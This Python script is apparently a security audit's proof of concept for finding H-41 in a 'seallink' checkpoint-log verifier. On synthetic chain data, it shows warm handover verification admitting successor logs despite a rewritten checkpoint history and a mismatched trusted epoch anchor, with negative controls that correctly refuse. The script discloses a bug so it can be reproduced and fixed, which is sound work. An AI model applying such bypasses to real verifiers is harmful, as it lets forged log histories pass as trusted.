#!/usr/bin/env python3
"""PoC for H-41 [HIGH] — Class I (Confirmed Spec + Impl Exploit):
Warm handover walk (_authenticate_predecessor_chain L12381-12496) bypasses
TrustedEpochAnchor (tea_verified_at) continuity after policy upgrade:
  1. Direct L_0 -> L_1 warm handover with non-terminal TEA at L_0 seq=2
     ADMITS L_1 even when persisted L_0 (max_seq=4, tea_verified_at=None)
     rewrote checkpoints_root dropping TEA's leaf C_2!
  2. Multi-hop L_0 -> L_1 -> L_2 warm handover even bypasses a TERMINAL TEA
     at L_0 whose checkpoint_state_id / denials_root differ from journal.log_heads[L_0]!
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H41:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H41-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict[str, Any] | None = None
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any]
) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=748000, update_height=748100)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ch = _make_chain(tip_h=750000)

    k_own, k_not, k_seal = _kp("own"), _kp("notary"), _kp("seal")
    n_reg = {"txid": _h32("not-fu"), "vout": 0}
    _add_name(ch, "id/notary", n_reg, k_own["owner_pol"], {"link": {"notary": k_not["xonly"]}})
    iss_pin = {
        "name": "id/notary",
        "owner_policy": k_own["owner_pol"],
        "registration": n_reg,
        "role_policy": {"m": 1, "pks": [k_not["xonly"]]},
    }

    gen_tx = _h32("l0-gen")
    _add_tx(ch, gen_tx, 748900, {"0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}})
    gen_op = {"txid": gen_tx, "vout": 0}
    lid0 = sl.compute_log_id("main", GENESIS, "notary", "id/notary", n_reg, gen_op)

    def _anchor_cp(
        p: dict[str, Any], txid: str, h: int, prev_tx: str, prev_vout: int
    ) -> tuple[dict[str, Any], str]:
        env = sl.sign_envelope(p, [k_not["sk"]])
        ch["txs"][prev_tx]["outputs"][str(prev_vout)]["spent_by_txid"] = txid
        _add_tx(
            ch, txid, h,
            {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
            inputs=[_w_input(ch, prev_tx, prev_vout, key_info=k_seal)],
            opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(env)).hex(),
        )
        return env, sl.checkpoint_state_id(p)

    # L_0: cp1 (h=749000), cp2 (h=749010, S2_real), cp3 (h=749020, REWRITES C_2 -> C_2_fake!), cp4 (h=749030, terminal handover!)
    cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid0, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": gen_op,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp1_tx = _h32("l0-cp1")
    cp1, s1 = _anchor_cp(cp1_p, cp1_tx, 749000, gen_tx, 0)
    c1 = sl.ckpt_leaf(1, s1)

    cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid0, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s1,
        "prev_log_outpoint": {"txid": cp1_tx, "vout": 1}, "role": "notary", "seq": 2, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp2_tx = _h32("l0-cp2")
    cp2, s2_real = _anchor_cp(cp2_p, cp2_tx, 749010, cp1_tx, 1)

    # Dishonest operator rewrites checkpoints_root at cp3 substituting FAKE C_2!
    c2_fake = sl.ckpt_leaf(2, _h32("forged-s2-rewritten"))
    cp3_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1, c2_fake]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": lid0, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": s2_real,
        "prev_log_outpoint": {"txid": cp2_tx, "vout": 1}, "role": "notary", "seq": 3, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp3_tx = _h32("l0-cp3")
    cp3, s3 = _anchor_cp(cp3_p, cp3_tx, 749020, cp2_tx, 1)
    c3 = sl.ckpt_leaf(3, s3)

    # L_0 terminates at cp4 (seq=4, terminal=True, handover_next_policy=k_seal) carrying rewritten checkpoints_root!
    cp4_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1, c2_fake, c3]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "handover_next_policy": k_seal["owner_pol"], "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": lid0, "network": "main", "prev_checkpoint_id": s3,
        "prev_log_outpoint": {"txid": cp3_tx, "vout": 1}, "role": "notary", "seq": 4, "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }
    cp4_tx = _h32("l0-cp4-term")
    cp4, s4 = _anchor_cp(cp4_p, cp4_tx, 749030, cp3_tx, 1)

    # Handover to L_1 seq=1 spending (cp4_tx, 1)
    l1_gen_op = {"txid": cp4_tx, "vout": 1}
    lid1 = sl.compute_log_id(
        "main", GENESIS, "notary", "id/notary", n_reg, l1_gen_op,
        predecessor_log_id=lid0, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    l1_cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l1_gen_op, "issuer": iss_pin, "log_id": lid1, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "predecessor_log_id": lid0,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": l1_gen_op,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l1_cp1_tx = _h32("l1-cp1")
    l1_cp1, _ = _anchor_cp(l1_cp1_p, l1_cp1_tx, 749040, cp4_tx, 1)

    # Step 1: Verifier cold-starts at L_0 seq=4 BEFORE configuring TEA (persists tea_verified_at=None!)
    # (Temporarily view chain before L_1 matured so L_0 cp4 is head.)
    ch_pre_l1 = copy.deepcopy(ch)
    del ch_pre_l1["txs"][l1_cp1_tx]
    del ch_pre_l1["txs"][cp4_tx]["outputs"]["1"]["spent_by_txid"]
    j_warm = sv.FencedJournal(_h32("j-warm"), chain_scope=("main", GENESIS))
    r_cold4 = v.verify_log_checkpoint(cp4, cp4_tx, _clean_ch(ch_pre_l1), journal=j_warm)
    assert r_cold4.verdict == "ADMIT", r_cold4
    assert "tea_verified_at" not in j_warm.log_heads[lid0]

    # Step 2: Admin later configures non-terminal TEA at L_0 seq=2 (pinning S2_real!)
    tea_l0_s2 = {
        "checkpoint_state_id": s2_real,
        "checkpoint_txid": cp2_tx,
        "checkpoints_root": cp2_p["checkpoints_root"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": gen_op,
        "issuer_name": "id/notary",
        "issuer_registration": n_reg,
        "log_id": lid0,
        "log_root_height": 749000,
        "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1,
        "root_log_id": lid0,
        "seq": 2,
        "terminal": False,
    }

    # NEGATIVE CONTROL A: Same-log verification of L_0 seq=4 on j_warm WITH TEA properly REFUSES CHAIN_FRAME_INVALID
    # (because D26-FIX-05 checks tea_verified_at on same-log path L13600)!
    r_nc_same = v.verify_log_checkpoint(cp4, cp4_tx, _clean_ch(ch_pre_l1), journal=j_warm, trusted_epoch_anchor=tea_l0_s2)
    assert (r_nc_same.verdict, r_nc_same.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_nc_same

    # NEGATIVE CONTROL B: Cold verification of L_1 seq=1 with predecessor_chain=[cp4] WITH TEA ALSO REFUSES CHAIN_FRAME_INVALID
    # (because Pass 2 verifies cp4 against TEA and detects that C_2_real is missing from cp4.checkpoints_root)!
    j_cold = sv.FencedJournal(_h32("j-cold"), chain_scope=("main", GENESIS))
    r_nc_cold = v.verify_log_checkpoint(
        l1_cp1, l1_cp1_tx, _clean_ch(ch),
        predecessor_chain=[{"checkpoint": cp4, "checkpoint_txid": cp4_tx}],
        journal=j_cold, trusted_epoch_anchor=tea_l0_s2,
    )
    assert (r_nc_cold.verdict, r_nc_cold.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_nc_cold
    print("[PASS] H-41 Neg Controls: Same-log cp4 & cold handover L_1 both REFUSE CHAIN_FRAME_INVALID when TEA (S2_real) is pinned!")

    # POSITIVE EXPLOIT 1: Warm handover L_1 seq=1 on j_warm WITHOUT predecessor_chain BYPASSES tea_verified_at
    # in _authenticate_predecessor_chain L12400 (_join_warm_tea) and RETURNS ADMIT!!
    r_exp = v.verify_log_checkpoint(
        l1_cp1, l1_cp1_tx, _clean_ch(ch), journal=j_warm, trusted_epoch_anchor=tea_l0_s2
    )
    assert r_exp.verdict == "ADMIT", f"Expected warm handover TEA bypass ADMIT, got {r_exp}"
    assert lid1 in j_warm.log_heads
    print("[PASS] H-41 Exploit 1 (EXPLOIT): Warm handover L_0 -> L_1 bypassed missing tea_verified_at on rewritten L_0 and ADMITTED L_1 under pinned TEA!")

    # POSITIVE EXPLOIT 2 (Even stronger!): 2-hop warm handover L_0 -> L_1 -> L_2 bypasses even a TERMINAL TEA
    # on L_0 whose checkpoint_state_id & denials_root DISAGREE with journal.log_heads[L_0]!
    # Make L_1 terminate at seq=2 and hand over to L_2 seq=1; persist L_1_term into j_warm;
    # then pin a TERMINAL TEA at L_0 with a COMPLETELY DIFFERENT checkpoint_state_id / denials_root!
    l1_c1 = sl.ckpt_leaf(1, sl.checkpoint_state_id(l1_cp1_p))
    l1_cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([l1_c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l1_gen_op, "handover_next_policy": k_seal["owner_pol"], "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": lid1, "network": "main", "predecessor_log_id": lid0,
        "prev_checkpoint_id": sl.checkpoint_state_id(l1_cp1_p), "prev_log_outpoint": {"txid": l1_cp1_tx, "vout": 1},
        "role": "notary", "seq": 2, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    l1_cp2_tx = _h32("l1-cp2-term")
    l1_cp2, _ = _anchor_cp(l1_cp2_p, l1_cp2_tx, 749050, l1_cp1_tx, 1)
    assert v.verify_log_checkpoint(l1_cp2, l1_cp2_tx, _clean_ch(ch), journal=j_warm).verdict == "ADMIT"

    l2_gen_op = {"txid": l1_cp2_tx, "vout": 1}
    lid2 = sl.compute_log_id(
        "main", GENESIS, "notary", "id/notary", n_reg, l2_gen_op,
        predecessor_log_id=lid1, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    l2_cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l2_gen_op, "issuer": iss_pin, "log_id": lid2, "network": "main",
        "next_log_policy": k_seal["owner_pol"], "next_log_vout": 1, "predecessor_log_id": lid1,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": l2_gen_op,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l2_cp1_tx = _h32("l2-cp1")
    l2_cp1, _ = _anchor_cp(l2_cp1_p, l2_cp1_tx, 749060, l1_cp2_tx, 1)

    tea_l0_term_different = {
        "checkpoint_state_id": _h32("totally-different-terminal-sid"),
        "checkpoint_txid": _h32("totally-different-terminal-tx"),
        "checkpoints_root": _h32("totally-different-cr"),
        "denials_root": _h32("totally-different-dr"),
        "genesis_seal_outpoint": gen_op,
        "handover_next_policy": k_seal["owner_pol"],
        "handover_next_vout": 1,
        "issuer_name": "id/notary",
        "issuer_registration": n_reg,
        "log_id": lid0,
        "log_root_height": 749000,
        "root_log_id": lid0,
        "seq": 4,
        "terminal": True,
    }
    r_exp2 = v.verify_log_checkpoint(
        l2_cp1, l2_cp1_tx, _clean_ch(ch), journal=j_warm, trusted_epoch_anchor=tea_l0_term_different
    )
    assert r_exp2.verdict == "ADMIT", f"Expected 2-hop warm terminal TEA bypass ADMIT, got {r_exp2}"
    print("[PASS] H-41 Exploit 2 (EXPLOIT): 2-hop warm handover L_0 -> L_1 -> L_2 bypassed even a TERMINAL TEA with completely mismatched checkpoint_state_id / denials_root / txid (ADMIT)!")
    print("ALL H-41 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
